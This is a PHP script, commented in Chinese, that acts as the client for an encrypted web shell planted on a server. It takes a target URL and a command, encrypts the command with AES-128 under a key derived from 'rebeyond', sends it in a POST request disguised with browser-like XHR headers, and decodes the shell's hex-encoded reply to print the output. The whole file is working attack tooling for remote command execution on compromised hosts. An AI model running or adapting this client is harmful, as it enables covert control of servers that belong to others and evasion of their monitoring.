<?php
require_once __DIR__ . '/../traffic/browser_headers.php';
// d3b/ashx 命令壳客户端：raw AES(IV=key) 请求
// 响应恢复：壳响应 = Bhx(X)，X = Pd7r(bhx(输出)+Z+0x00 填充)=CBC-Dec
//   客户端恢复 = ①hex 解码得 X ②CBC-Enc(X, zeroIV, NoPadding)=t_padded ③hex 解码（Z 停）→ hex(输出) ④hex 解码 → 输出
// 用法: php d_send.php <url> <命令>
if ($argc < 3) { fwrite(STDERR, "用法: php d_send.php <url> <命令>\n"); exit(1); }
list(, $url, $cmd) = $argv;
$key = substr(md5("rebeyond"), 0, 16);
$body = openssl_encrypt($cmd, "AES-128-CBC", $key, OPENSSL_RAW_DATA, $key);
$ctx = stream_context_create(array("http" => array(
    "method" => "POST",
    "header" => implode("\r\n", browser_headers("xhr", $url, "application/octet-stream")) . "\r\n",
    "content" => $body,
    "timeout" => 20,
    "ignore_errors" => true,
)));
$resp = @file_get_contents($url, false, $ctx);
if ($resp === false) { echo "[FAIL] 无响应\n"; exit(1); }
// ① hex 解码响应 → X
$X = "";
for ($i = 0; $i < strlen($resp); $i += 2) {
    $X .= chr(hexdec(substr($resp, $i, 2)));
}
// ② CBC-Enc(X, zeroIV, NoPadding) → t_padded
$tp = openssl_encrypt($X, "AES-128-CBC", $key, OPENSSL_RAW_DATA | OPENSSL_ZERO_PADDING, str_repeat(chr(0), 16));
// ③ hex 解码 t_padded（Z 停）→ hex(输出)
$hx = "";
for ($i = 0; $i < strlen($tp); $i += 2) {
    $pair = substr($tp, $i, 2);
    if (!ctype_xdigit($pair)) { break; }   // Z 终止符
    $hx .= $pair;
}
// ④ hex 解码 hex(输出) → 输出
$out = "";
for ($i = 0; $i < strlen($hx); $i += 2) {
    $out .= chr(hexdec(substr($hx, $i, 2)));
}
echo "CMD: " . $cmd . "\n---\n" . $out . "\n";
